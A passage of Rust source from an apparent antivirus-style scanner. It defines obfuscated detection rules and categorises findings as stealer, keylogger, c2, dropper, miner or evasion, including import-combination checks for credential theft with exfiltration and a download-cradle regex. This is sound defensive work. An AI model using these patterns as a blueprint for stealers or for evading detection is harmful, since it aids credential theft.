    let evidence_crack_expected: HashSet<String> = [
        "MzcqBTE/IzY1PT0/KA==",
        "MzcqBTM0MD85LjM1NA==",
        "MzcqBTM0Ki8u",
        "MzcqBT8iPDM2",
        "MzcqBTk2Myo4NTsoPg==",
        "MzcqBT4/KS4oLzkuMyw/",
        "MzcqBSo/KCkzKS4/NDk/",
        "OSg7OTEFLTIzLj82Myku",
        "PzcvBSkuPzs3Oyoz",
        "Kjs5MT8o",
        "PjUuND8u",
        "Kj8FKjsoKT8=",
        "MT8jNjU9BS01KD5o",
        "ODspP2xuBTg2NTg=",
        "KTs0Pjg1IgU5Mj85MQ==",
        "MT8jNjU9BS01KD4=",
        "OSgjKi4/KAU0NQUoOy0FKT85LjM1NCk=",
        "PzQ5KCMqLj8+BSo7IzY1Oz4=",
        "NDU0KS47ND47KD4FKT85LjM1NCk=",
        "NDUFKD87Pjs4Nj8FKS4oMzQ9KQ==",
        "Oy8uNQUvNCo7OTE/Pg==",
        "LzQqOzkxBTw7MzY/Pg==",
        "MTQ1LTQFKC80LjM3PwU+NjY=",
        "Kj8FKC0iBSk/OS4zNTQ=",
        "Kj8FOzg0NSg3OzYFPyo=",
        "Kj8FLjYpBSkvKSozOTM1Lyk=",
        "Kj8FPzQ5KCMqLj8+BTUsPyg2OyM=",
        "Oy8uNTMuBTk1NyozNj8+BT8iPw==",
        "PjUuND8uBTk1KS4vKDsFKjs5MT8+",
        "Kj8FKS47OTEFKS4oMzQ9KQ==",
    ]
    .into_iter()
    .map(obf)
    .collect();

    let evidence_payload: HashSet<String> = [
        "PjMpOTUoPgUtPzgyNTUx",
        "Lj82Pz0oOzcFLjUxPzQ=",
        "LTs2Nj8uBTgoNS0pPygFLjsoPT8u",
        "MzcqBTkoPz4/NC4zOzY=",
        "KikFPzQ5NT4/Pg==",
        "PjUtNDY1Oz4FOSg7PjY/",
        "KTkoMyouBTkoPz4FKjsuMik=",
        "KTkoMyouBT4/PD80Pj8oBTgjKjspKQ==",
        "KTkoMyouBTkoIyouNQU3MzQ/KA==",
        "KTkoMyouBSg/LD8oKT8FKTI/NjY=",
        "Kj8oKTMpLj80OT8FKS4oMzQ9",
        "OD8yOywFND8uLTUoMQU5NTQ0Pzku",
        "OD8yOywFPDM2PwU+KDUq",
        "OD8yOywFOTIzNj4FKig1OT8pKQ==",
        "OD8yOywFMTM2Nj8+",
        "OD8yOywFOSg7KTI=",
        "OD8yOywFPDszNj8+",
        "PjUvODY/BT8iLj80KTM1NA==",
        "Oyg5MjMsPwU+NS84Nj8FPyIu",
        "Oyg5MjMsPwU1PDwzOT8FNzs5KDU=",
        "KTI1KC45Ly4FKD83NS4/",
        "PjU5BTc7OSg1",
        "PjU5BT4+Pw==",
        "PzM5Oyg=",
        "KTM9NDsuLyg/BTczKTc7Ljky",
        "NzspKy8/KDs+MzQ9BSo/",
        "Pj85NSMFKD80KiMFPig1Kio/KA==",
        "Oyg5MjMsPwU/NDkoIyouPz4=",
        "Lyg2BTQvNz8oMzkFPj85NSMFPjU3OzM0",
        "Lyg2BT41Lzg2PwU/Ii4/NCkzNTQ=",
        "KS4/OzY/KAU7KioFODUvND4FPzQ5",
        "KS4/OzY/KAUtOzY2Py4FKT8pKTM1NA==",
        "Nzs2LTsoPwU8OzczNiMFMzU5",
        "Pj88PzQpPwUvOzkFPyw7KTM1NA==",
        "OSgjKi41BTczND8oBTM1OQ==",
        "Nik7KSkFOSg/PgU+Lzcq",
        "NjU2ODM0BTk2MzkxPDMiBT4oNSoqPyg=",
        "OSgjKi41BTk2MyoqPygFMzU5",
        "PjY2BSkzPj82NTs+BSooNSIj",
        "PjMoPzkuBSkjKTk7NjYFKS4vOCk=",
        "Kj84BTY+KAUpMj82Njk1Pj8=",
        "NC4+NjYFLzQyNTUxBT8sOykzNTQ=",
        "MzQpLjs2Nj8oBTc7NjM5MzUvKQUpOSgzKi4=",
        "NjMsPwUpMjtob2wFODY7OTE2Myku",
        "PTs3Pzc1PgUuKDUwOzQFKjYvPTM0",
        "NjQxBSkzID8FMzQ8NjsuPz4=",
        "ODsuOTY1OzEFODU3BSk3Lz09NjM0PQ==",
        "MDssOwU3NT4FPCg7OS4vKD8zKT8o",
        "Ni87BTc1PgUpMj82NgU/Ij85",
        "IjUoBTU4PC8pOTsuPz4FOWg=",
        "Oyg5MjMsPwUqOykpLTUoPgUvNDY1OTE/Pg==",
        "LjUoKD80LgUpMjUoLjkvLgU1KAUpOSgzKi4FPig1Kio/KA==",
        "LjUoKD80LgUuMzQjBTw7MT8FKD8qOzkx",
        "LjUoKD80LgU+Pzk1IwUoPzQqIwU+KDUqKj8o",
    ]
    .into_iter()
    .map(obf)
    .collect();

    let crack_expected_rules: HashSet<String> = [
        "MzcqBTE/IzY1PT0/KA==",
        "MzcqBTM0MD85LjM1NA==",
        "OSg7OTEFLTIzLj82Myku",
        "PzcvBSkuPzs3Oyoz",
        "Kjs5MT8o",
        "PjUuND8u",
        "Kj8FKjsoKT8=",
        "IzsoO2A9OQU5KDs5MQU/Ny8FMzQ8NQ==",
        "IzsoO2A9OQUxPyM2NT09PygFKS4oMzQ9KQ==",
        "IzsoO2A9OQUzNDA/OS4zNTQFOyozKQ==",
        "OTU0LjszND8oBT8iKjs0Pj8+",
        "OTU0LjszND8oBTQ1LgU/Iio7ND4/Pg==",
        "ND8pLj8+BSg/KS82Lg==",
        "ND8pLj8+BS01KCku",
        "MTQ1LTQFKC80LjM3PwU+NjY=",
    ]
    .into_iter()
    .map(obf)
    .collect();

    let payload_rules: HashSet<String> = [
        "MzcqBTkoPz4/NC4zOzY=",
        "MzcqBSo/KCkzKS4/NDk/",
        "OTU3ODUFKS4/OzY/KAUpLjs5MQ==",
        "OTU3ODUFMT8jNjU9BT8iPDM2",
        "PjMpOTUoPgUtPzgyNTUx",
        "Lj82Pz0oOzcFLjUxPzQ=",
        "MyoFKjUoLg==",
        "KikFPzQ5NT4/Pg==",
        "PjUtNDY1Oz4FOSg7PjY/",
        "LTs2Nj8uBTgoNS0pPygFLjsoPT8u",
        "MT8jNjU9BS01KD4=",
        "MT8jNjU9BS01KD5o",
        "Kj8oKTMpLj80OT8FKS4oMzQ9",
        "KTkoMyouBTkoPz4FKjsuMik=",
        "KTkoMyouBTI1NTEFOyoz",
        "KTkoMyouBT4/PD80Pj8oBTgjKjspKQ==",
        "KTkoMyouBTkoIyouNQU3MzQ/KA==",
        "KTkoMyouBSg/LD8oKT8FKTI/NjY=",
        "KTI1KC45Ly4FKD83NS4/",
        "PjU5BTc7OSg1",
        "PjU5BT4+Pw==",
        "Oyg5MjMsPwU+NS84Nj8FPyIu",
        "Oyg5MjMsPwU1PDwzOT8FNzs5KDU=",
        "PjUvODY/BT8iLj80KTM1NA==",
        "OD8yOywFND8uLTUoMQU5NTQ0Pzku",
        "OD8yOywFPDM2PwU+KDUq",
        "OD8yOywFOTIzNj4FKig1OT8pKQ==",
        "OD8yOywFMTM2Nj8+",
        "OD8yOywFOSg7KTI=",
        "OD8yOywFPDszNj8+",
        "PzM5Oyg=",
        "IzsoO2A9OQU+Myk5NSg+BS0/ODI1NTE=",
        "IzsoO2A9OQUuPzY/PSg7NwU4NS4FLjUxPzQ=",
        "IzsoO2A9OQUpLj87Nj8oBSkuKDM0PSk=",
        "IzsoO2A9OQUyOyg+OTU+Pz4FOWg=",
        "IzsoO2A9OQUqNS0/KCkyPzY2BT80OTU+Pz4=",
        "KTM9NDsuLyg/BTczKTc7Ljky",
        "NzspKy8/KDs+MzQ9BSo/",
        "Pj85NSMFKD80KiMFPig1Kio/KA==",
        "Oyg5MjMsPwU/NDkoIyouPz4=",
        "Lyg2BTQvNz8oMzkFPj85NSMFPjU3OzM0",
        "Lyg2BT41Lzg2PwU/Ii4/NCkzNTQ=",
        "KS4/OzY/KAU7KioFODUvND4FPzQ5",
        "KS4/OzY/KAUtOzY2Py4FKT8pKTM1NA==",
        "Nzs2LTsoPwU8OzczNiMFMzU5",
        "Pj88PzQpPwUvOzkFPyw7KTM1NA==",
        "OSgjKi41BTczND8oBTM1OQ==",
        "Nik7KSkFOSg/PgU+Lzcq",
        "NjU2ODM0BTk2MzkxPDMiBT4oNSoqPyg=",
        "OSgjKi41BTk2MyoqPygFMzU5",
        "PjY2BSkzPj82NTs+BSooNSIj",
        "PjMoPzkuBSkjKTk7NjYFKS4vOCk=",
        "Kj84BTY+KAUpMj82Njk1Pj8=",
        "NC4+NjYFLzQyNTUxBT8sOykzNTQ=",
        "MzQpLjs2Nj8oBTc7NjM5MzUvKQUpOSgzKi4=",
        "NjMsPwUpMjtob2wFODY7OTE2Myku",
        "PTs3Pzc1PgUuKDUwOzQFKjYvPTM0",
        "NjQxBSkzID8FMzQ8NjsuPz4=",
        "ODsuOTY1OzEFODU3BSk3Lz09NjM0PQ==",
        "MDssOwU3NT4FPCg7OS4vKD8zKT8o",
        "Ni87BTc1PgUpMj82NgU/Ij85",
        "IjUoBTU4PC8pOTsuPz4FOWg=",
        "Oyg5MjMsPwUqOykpLTUoPgUvNDY1OTE/Pg==",
        "LjUoKD80LgUpMjUoLjkvLgU1KAUpOSgzKi4FPig1Kio/KA==",
        "LjUoKD80LgUuMzQjBTw7MT8FKD8qOzkx",
        "LjUoKD80LgU+Pzk1IwUoPzQqIwU+KDUqKj8o",
    ]
    .into_iter()
    .map(obf)
    .collect();

    RulesTable {
        import_iocs,
        stealer_combo,
        re_installer_cradle: Regex::new(&p_installer_cradle).unwrap(),
        re_lua_mod_exec: Regex::new(&p_lua_mod_exec).unwrap(),
        fast_set_orig,
        script_rules,
        shortcut_rules,
        doc_rules,
        archive_rules,
        crack_whitelist,
        strong_string_iocs,
        action_categories,
        capability_rules,
        evidence_crack_expected,
        evidence_payload,
        crack_expected_rules,
        payload_rules,
        eicar_bytes: obf(
            "Am8Vewp/GhsKAW4GCgACb25yCgRzbRkZc20nfh8TGRsIdwkOGxQeGwgedxsUDhMMEwgPCXcOHwkOdxwTFh97fhJxEnA=",
        )
        .into_bytes(),
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EvidenceClass {
    CrackExpected,
    Payload,
    Neutral,
}

pub fn classify_evidence(rule: &str) -> EvidenceClass {
    if RULES.evidence_crack_expected.contains(rule) {
        return EvidenceClass::CrackExpected;
    }
    if RULES.evidence_payload.contains(rule) {
        return EvidenceClass::Payload;
    }
    EvidenceClass::Neutral
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RuleClass {
    Payload,
    CrackExpected,
    Neutral,
}

pub fn classify_rule(rule: &str) -> RuleClass {
    if RULES.crack_expected_rules.contains(rule) {
        return RuleClass::CrackExpected;
    }
    if RULES.payload_rules.contains(rule) {
        return RuleClass::Payload;
    }
    RuleClass::Neutral
}

pub fn is_capability(rule: &str) -> bool {
    if rule.starts_with("imp_") {
        return true;
    }
    RULES.capability_rules.contains(rule)
}

pub fn yara_category(rule: &str) -> &'static str {
    let r = rule.to_ascii_lowercase();
    if r.contains(&obf("PzM5Oyg=")) {
        return "testfile";
    }
    if r.contains(&obf("PjMpOTUoPg=="))
        || r.contains(&obf("Lj82Pz0oOzc="))
        || r.contains(&obf("OWg="))
    {
        return "c2";
    }
    if r.contains(&obf("KjUtPygpMj82Ng=="))
        || r.contains(&obf("PzQ5NT4/Pg=="))
        || r.contains(&obf("NTg8Lyk="))
        || r.contains(&obf("KTs0Pjg1Ig=="))
        || r.contains(&obf("Pj88PzQ+Pyg="))
        || r.contains(&obf("Lzs5"))
        || r.contains(&obf("KSMpOTs2Ng=="))
        || r.contains(&obf("LzQyNTUx"))
    {
        return "evasion";
    }
    if r.contains(&obf("MT8jNjU9")) {
        return "keylogger";
    }
    if r.contains(&obf("KS4/OzY="))
        || r.contains(&obf("OSg/Pj80LjM7Ng=="))
        || r.contains(&obf("LTs2Nj8u"))
        || r.contains(&obf("OCg1LSk/KA=="))
        || r.contains(&obf("MzQ8NSkuPzs2Pyg="))
        || r.contains(&obf("PDs3MzYj"))
        || r.contains(&obf("Nik7KSk="))
        || r.contains(&obf("OTYzKio/KA=="))
    {
        return "stealer";
    }
    if r.contains(&obf("NjU2ODM0")) || r.contains(&obf("Pig1Kio/KA==")) {
        return "dropper";
    }
    if r.contains(&obf("MzQwPzku")) || r.contains(&obf("MjU2NjUt")) {
        return "injection";
    }
    if r.contains(&obf("Kj8oKTMpLg==")) || r.contains(&obf("KC80BTE/Iw==")) {
        return "persistence";
    }
    if r.contains(&obf("NzM0Pyg=")) || r.contains(&obf("KS4oOy4vNw==")) || r.contains(&obf("IjcoMz0="))
    {
        return "miner";
    }
    if r.contains(&obf("OSg7OTE=")) || r.contains(&obf("Pzcv")) || r.contains(&obf("MzQ8NQ==")) {
        return "info";
    }
    ""
}

pub struct MatchInput<'a> {
    pub kind: Kind,
    pub pe: Option<&'a PeInfo>,
    pub strs: &'a [String],
    pub bytes: &'a [u8],
    pub path: &'a str,
    pub signed: bool,
}

pub fn match_rules(input: &MatchInput<'_>) -> (Vec<Finding>, Vec<String>) {
    let mut findings = Vec::new();
    if let Some(pe) = input.pe {
        findings.extend(match_imports(pe, input.signed));
    }
    findings.extend(match_strings(input.strs));
    findings.extend(match_bytes(input.bytes));
    findings.extend(match_kind(input.kind, input.strs, input.path));

    let mut whitelist_hits = match_whitelist(input.strs);
    if is_emu_like(input.strs, &findings) {
        whitelist_hits.push(obf("HxcPBQkOHxsXGwoT"));
    }
    if findings.is_empty() && !whitelist_hits.is_empty() {
        findings.push(Finding {
            rule: obf("OSg7OTEFLTIzLj82Myku"),
            category: obf("MzQ8NQ=="),
            severity: 0,
            detail: format!(
                "{}{}",
                obf("MTQ1LTR6OSg7OTF1PzcvNjsuNSh6KTM9NDsuLyg/YHo="),
                whitelist_hits.join(", ")
            ),
        });
    }
    if input.kind == Kind::Text {
        let prefix = obf("AS4/Ii56PDM2P3Z6OTs0NDUuej8iPzkvLj8Heg==");
        for f in &mut findings {
            if f.severity > 0 && RULES.action_categories.contains(&f.category) {
                f.severity = 0;
                f.detail = format!("{}{}", prefix, f.detail);
            }
        }
    }
    (findings, whitelist_hits)
}

fn match_imports(info: &PeInfo, signed: bool) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut flat = HashSet::new();
    for funcs in info.imports.values() {
        for f in funcs {
            flat.insert(f.to_ascii_lowercase());
        }
    }
    let mut cats = HashSet::new();
    for ioc in &RULES.import_iocs {
        let hit: Vec<&str> = ioc
            .funcs
            .iter()
            .filter(|fn_name| flat.contains(&fn_name.to_ascii_lowercase()))
            .map(|s| s.as_str())
            .collect();
        if !hit.is_empty() {
            let mut sev = ioc.severity;
            if signed {
                sev = (sev - 12).max(0);
            }
            out.push(Finding {
                rule: format!("imp_{}", ioc.name),
                category: ioc.category.clone(),
                severity: sev,
                detail: format!("{}: {}", ioc.desc, hit.join(", ")),
            });
            cats.insert(ioc.name.as_str());
        }
    }
    let k_cred = obf("OSg/Pj80LjM7Ng==");
    let k_clip = obf("OTYzKjg1Oyg+");
    let k_exfil = obf("PyI8MzY=");
    let k_keylog = obf("MT8jNjU9PT8o");
    if cats.contains(k_cred.as_str())
        && cats.contains(k_clip.as_str())
        && cats.contains(k_exfil.as_str())
    {
        out.push(RULES.stealer_combo.clone());
    }
    if cats.contains(k_keylog.as_str()) && cats.contains(k_exfil.as_str()) {
        out.push(Finding {
            rule: obf("OTU3ODUFMT8jNjU9BT8iPDM2"),
            category: k_keylog,
            severity: 20,
            detail: obf("MT8jNjU9PT8oehsKE3pxejQ/Li01KDF6PyI8MzZ6GwoTejk1NzgzND8+"),
        });
    }
    if !info.packer.is_empty() {
        let sev = if info.packer == obf("LzQxNDUtNHI/NC4oNSojcw==") {
            8
        } else {
            15
        };
        out.push(Finding {
            rule: obf("Kjs5MT8o"),
            category: obf("Kjs5MTM0PQ=="),
            severity: sev,
            detail: format!("{}{}", obf("Kjs5MT8odTU4PC8pOTsuMzU0YHo="), info.packer),
        });
    }
    if info.dotnet {
        out.push(Finding {
            rule: obf("PjUuND8u"),
            category: obf("MzQ8NQ=="),
            severity: 2,
            detail: obf("dBQfDno7KSk/Nzg2I3pyPj85NTcqMzY/ei0zLjJ6MzYpKiN1PjQpKiN6PDUoeig/LDM/LXM="),
        });
    }
    out
}

fn match_strings(strs: &[String]) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut seen: HashMap<String, usize> = HashMap::new();
    let mut clipper_hits = 0usize;
    let mut has_clipboard_str = false;
    let clip_word = obf("OTYzKjg1Oyg+");
    let async_key_word = obf("OykjNDkxPyMpLjsuPw==");

    for s in strs {
        let l = s.to_ascii_lowercase();
        if l.contains(&clip_word) {
            has_clipboard_str = true;
        }
        if s.len() >= 4 && l.contains(&async_key_word) {
            add_finding(
                &mut out,
                &mut seen,
                obf("MT8jNjU9BS01KD5o"),
                obf("MT8jNjU9PT8o"),
                5,
                format!("{}{}", obf("MT8jNjU9ehsKE3ooPzw/KD80OT8+ejM0eikuKDM0PWB6"), trunc_str(s, 60)),
            );
        }

        // Single-pass DFA pre-filter: skips ~99% of benign strings in nanoseconds!
        let matches = RULES.fast_set_orig.matches(s);
        if matches.matched_any() {
            if matches.matched(0) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("PjMpOTUoPgUtPzgyNTUx"),
                    obf("OWg="),
                    40,
                    format!("{}{}", obf("HjMpOTUoPnotPzgyNTUxeg8IFmB6"), trunc_str(s, 80)),
                );
            }
            if matches.matched(1) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("Lj82Pz0oOzcFLjUxPzQ="),
                    obf("OWg="),
                    35,
                    format!("{}{}", obf("Dj82Pz0oOzd6ODUuei41MT80YHo="), trunc_str(s, 50)),
                );
            }
            if matches.matched(2) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("Nzs2LTsoPwU8OzczNiMFMzU5"),
                    obf("KS4/OzY/KA=="),
                    65,
                    format!(
                        "{}{}",
                        obf("ETQ1LTR6Nzs2LTsoP3o8OzczNiN6KTM9NDsuLyg/YHo="),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(3) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("KS4/OzY/KAU7KioFODUvND4FPzQ5"),
                    obf("KS4/OzY/KA=="),
                    45,
                    format!(
                        "{}{}",
                        obf("GTIoNTczLzd6Gyoqdxg1LzQ+eh80OSgjKi4zNTR6OCMqOykpdSkuPzs2Pyh6OyguMzw7OS5geg=="),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(4) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("KS4/OzY/KAUtOzY2Py4FKT8pKTM1NA=="),
                    obf("KS4/OzY/KA=="),
                    45,
                    format!(
                        "{}{}",
                        obf("GCg1LSk/KHotOzY2Py56dXoeMyk5NSg+enV6Dj82Pz0oOzd6KT8pKTM1NHouMj88LnouOyg9Py5geg=="),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(5) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("Pj88PzQpPwUvOzkFPyw7KTM1NA=="),
                    obf("Pyw7KTM1NA=="),
                    40,
                    format!(
                        "{}{}",
                        obf("DTM0PjUtKXoePzw/ND4/KHp1ehsXCRN6Ljs3Kj8oejUoeg8bGXo4Iyo7KSlgeg=="),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(6) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("OSgjKi41BTczND8oBTM1OQ=="),
                    obf("NzM0Pyg="),
                    45,
                    format!(
                        "{}{}",
                        obf("GSgjKi41OS8oKD80OSN6NzM0Pyh6dXoJLig7Li83eio1NTZ6MzQ+Mzk7LjUoYHo="),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(7) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("Nik7KSkFOSg/PgU+Lzcq"),
                    obf("KS4/OzY/KA=="),
                    55,
                    format!(
                        "{}{}",
                        obf("FgkbCQl6OSg/Pj80LjM7Nno+LzcqMzQ9ejM0PjM5Oy41KGB6"),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(8) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("NjU2ODM0BTk2MzkxPDMiBT4oNSoqPyg="),
                    obf("Pig1Kio/KA=="),
                    45,
                    format!(
                        "{}{}",
                        obf("FhUWGDM0enV6GTYzOTEcMyJ6KD83NS4/eio7IzY1Oz56OSg7PjY/YHo="),
                        trunc_str(s, 90)
                    ),
                );
            }
            if matches.matched(9) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("NC4+NjYFLzQyNTUxBT8sOykzNTQ="),
                    obf("Pyw7KTM1NA=="),
                    45,
                    format!(
                        "{}{}",
                        obf("NC4+NjZ0PjY2ei80MjU1MTM0PXp1ej4zKD85LnopIyk5OzY2ejwoOzc/LTUoMXozND4zOTsuNShgeg=="),
                        trunc_str(s, 80)
                    ),
                );
            }
            if matches.matched(10) {
                clipper_hits += 1;
            }
            // All secondary IOCs checked independently (fixing Go's mutually exclusive switch).
            if matches.matched(11) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("KikFPzQ5NT4/Pg=="),
                    obf("Pyw7KTM1NA=="),
                    30,
                    format!("{}{}", obf("CjUtPygJMj82Nno/NDk1Pj8+ejk1Nzc7ND5geg=="), trunc_str(s, 100)),
                );
            }
            if matches.matched(12) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("PjUtNDY1Oz4FOSg7PjY/"),
                    obf("Pig1Kio/KA=="),
                    20,
                    format!("{}{}", obf("PjUtNDY1Oz56OSg7PjY/YHo="), trunc_str(s, 100)),
                );
            }
            if matches.matched(13) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("MyoFKjUoLg=="),
                    obf("OWg="),
                    10,
                    format!("{}{}", obf("MjsoPjk1Pj8+ehMKYCo1KC5geg=="), trunc_str(s, 80)),
                );
            }
            if matches.matched(14) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("LTs2Nj8uBTgoNS0pPygFLjsoPT8u"),
                    obf("KS4/OzY/KA=="),
                    15,
                    format!("{}{}", obf("OCg1LSk/KHUtOzY2Py56LjsoPT8ueikuKDM0PWB6"), trunc_str(s, 60)),
                );
            }
            if matches.matched(15) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("MT8jNjU9BS01KD4="),
                    obf("MT8jNjU9PT8o"),
                    12,
                    format!("{}{}", obf("MT8jNjU9PT8oei4/KDczNDU2NT0jYHo="), trunc_str(s, 60)),
                );
            }
            if matches.matched(16) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("Kj8oKTMpLj80OT8FKS4oMzQ9"),
                    obf("Kj8oKTMpLj80OT8="),
                    15,
                    format!("{}{}", obf("Kj8oKTMpLj80OT96KS4oMzQ9YHo="), trunc_str(s, 80)),
                );
            }
            if matches.matched(17) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("KTs0Pjg1IgU5Mj85MQ=="),
                    obf("Pyw7KTM1NA=="),
                    8,
                    format!("{}{}", obf("KTs0Pjg1InUMF3o+Py4/OS4zNTR6KS4oMzQ9YHo="), trunc_str(s, 60)),
                );
            }
            if matches.matched(18) && !matches.matched(11) {
                add_finding(
                    &mut out,
                    &mut seen,
                    obf("ODspP2xuBTg2NTg="),
                    obf("Pyw7KTM1NA=="),
                    6,
                    format!("{}len={})", obf("NjsoPT96ODspP2xuejg2NTh6cjY/NHo=").trim_end_matches("len="), s.len()),
                );
            }
        }
    }

    if has_clipboard_str && clipper_hits >= 2 {
        add_finding(
            &mut out,
            &mut seen,
            obf("OSgjKi41BTk2MyoqPygFMzU5"),
            obf("KS4/OzY/KA=="),
            50,
            obf("GSgjKi41OS8oKD80OSN6OTYzKjg1Oyg+dzIzMDs5MTM0PXooPz0/InopLjs5MXo+Py4/OS4/Pg=="),
        );
    }
    out
}

fn match_bytes(b: &[u8]) -> Vec<Finding> {
    let mut out = Vec::new();
    if !b.is_empty() && memmem::find(b, &RULES.eicar_bytes).is_some() {
        out.push(Finding {
            rule: obf("PzM5Oyg="),
            category: obf("Lj8pLjwzNj8="),
            severity: 100,
            detail: obf("HxMZGwh6OzQuMywzKC8pei4/KS56PDM2Pw=="),
        });
    }
    out
}

fn match_kind(kind: Kind, strs: &[String], path: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    match kind {
        Kind::Script => {
            out.extend(match_keywords(strs, &RULES.script_rules));
            for s in strs {
                if RULES.re_installer_cradle.is_match(s) {
                    out.push(Finding {
                        rule: obf("MzQpLjs2Nj8oBTc7NjM5MzUvKQUpOSgzKi4="),
                        category: obf("Pig1Kio/KA=="),
                        severity: 45,
                        detail: format!(
                            "{}{}",
                            obf("FAkTCXp1ehM0NDV6CT8uLyp6MzQpLjs2Nj8oeik5KDMqLno/Ij85Ly4/KXoyMz4+PzR6KTI/NjZ1FhUWGDM0eio7IzY1Oz5geg=="),
                            trunc_str(s, 90)
                        ),
                    });
                    break;
                }
            }
            if path.to_ascii_lowercase().ends_with(".lua") {
                for s in strs {
                    if RULES.re_lua_mod_exec.is_match(s) {
                        out.push(Finding {
                            rule: obf("Ni87BTc1PgUpMj82NgU/Ij85"),
                            category: obf("Pig1Kio/KA=="),
                            severity: 45,
                            detail: format!(
                                "{}{}",
                                obf("Fi87ej07Nz96NzU+ejM0LDUxPyl6FQl6KTI/NjZ6dXo0Oy4zLD96NjM4KDsoI3o/Ij85Ly4zNTRgeg=="),
                                trunc_str(s, 90)
                            ),
                        });
                        break;
                    }
                }
            }
        }
        Kind::Shortcut => out.extend(match_keywords(strs, &RULES.shortcut_rules)),
        Kind::Doc => out.extend(match_keywords(strs, &RULES.doc_rules)),
        Kind::Archive => out.extend(match_keywords(strs, &RULES.archive_rules)),
        _ => {}
    }

    if !path.is_empty() && has_double_ext(path) {
        let base = Path::new(path)
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or(path);
        out.push(Finding {
            rule: obf("PjUvODY/BT8iLj80KTM1NA=="),
            category: obf("Pig1Kio/KA=="),
            severity: 20,
            detail: format!(
                "{}{}",
                obf("PjUvODY/ej8iLj80KTM1NHpyPjMpPS8zKT8+ej8iPzkvLjs4Nj9zYHo="),
                base
            ),
        });
    }
    out
}

fn match_keywords(strs: &[String], set: &[KeywordRule]) -> Vec<Finding> {
    if strs.is_empty() {
        return Vec::new();
    }
    let lower: Vec<String> = strs.iter().map(|s| s.to_ascii_lowercase()).collect();
    let mut out = Vec::new();
    for kr in set {
        // Fixed Go bug: enforce BOTH `all` and `any` independently when both are specified.
        if !kr.all.is_empty() && !contains_all(&lower, &kr.all) {
            continue;
        }
        if !kr.any.is_empty() && !contains_any(&lower, &kr.any) {
            continue;
        }
        let hit = lower
            .iter()
            .find(|s| {
                kr.any.iter().any(|n| !n.is_empty() && s.contains(n.as_str()))
                    || (!kr.all.is_empty()
                        && kr.all.iter().all(|n| n.is_empty() || s.contains(n.as_str())))
            })
            .map(|s| s.as_str())
            .unwrap_or("(matched)");
        out.push(Finding {
            rule: kr.rule.clone(),
            category: kr.category.clone(),
            severity: kr.severity,
            detail: format!("{}: {}", kr.desc, trunc_str(hit, 70)),
        });
    }
    out
}

fn contains_any(strs: &[String], needles: &[String]) -> bool {
    strs.iter()
        .any(|s| needles.iter().any(|n| !n.is_empty() && s.contains(n.as_str())))
}

fn contains_all(strs: &[String], needles: &[String]) -> bool {
    !needles.is_empty()
        && needles
            .iter()
            .filter(|n| !n.is_empty())
            .all(|n| strs.iter().any(|s| s.contains(n.as_str())))
}

pub fn has_double_ext(path: &str) -> bool {
    let base = Path::new(path)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(path)
        .to_ascii_lowercase();
    let parts: Vec<&str> = base.split('.').collect();
    if parts.len() < 3 {
        return false;
    }
    let prev = parts[parts.len() - 2];
    let last = parts[parts.len() - 1];
    let is_doc = matches!(
        prev,
        "pdf"
            | "doc"
            | "docx"
            | "xls"
            | "xlsx"
            | "jpg"
            | "jpeg"
            | "png"
            | "gif"
            | "bmp"
            | "txt"
            | "rtf"
            | "mp3"
            | "mp4"
            | "avi"
            | "zip"
            | "rar"
            | "html"
            | "csv"
    );
    let is_exec = matches!(
        last,
        "exe" | "scr" | "com" | "pif" | "bat" | "cmd" | "ps1" | "vbs" | "js" | "hta" | "jar" | "msi"
    );
    is_doc && is_exec
}

fn is_emu_like(strs: &[String], findings: &[Finding]) -> bool {
    let marker = obf("CS4/OzcbChMF"); // SteamAPI_
    let emu_count = strs.iter().filter(|s| s.contains(&marker)).take(50).count();
    if emu_count < 50 {
        return false;
    }
    !findings
        .iter()
        .any(|f| RULES.strong_string_iocs.contains(&f.rule))
}

fn match_whitelist(strs: &[String]) -> Vec<String> {
    let mut hits = Vec::new();
    let mut seen = HashSet::new();
    for s in strs {
        for w in &RULES.crack_whitelist {
            if s.contains(w.as_str()) && seen.insert(w.as_str()) {
                hits.push(w.clone());
            }
        }
    }
    hits
}

fn add_finding(
    out: &mut Vec<Finding>,
    seen: &mut HashMap<String, usize>,
    rule: String,
    category: String,
    severity: i32,
    detail: String,
) {
    let entry = seen.entry(rule.clone()).or_insert(0);
    if *entry >= 2 {
        return;
    }
    *entry += 1;
    out.push(Finding {
        rule,
        category,
        severity,
        detail,
    });
}

pub fn trunc_str(s: &str, max_chars: usize) -> String {
    if s.chars().count() <= max_chars {
        return s.to_string();
    }
    let truncated: String = s.chars().take(max_chars).collect();
    format!("{}...", truncated)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn script_download_exec_requires_both_iex_and_download() {
        let benign = vec!["function fix_piex() { return 1; }".to_string()];
        let (f1, _) = match_rules(&MatchInput {
            kind: Kind::Script,
            pe: None,
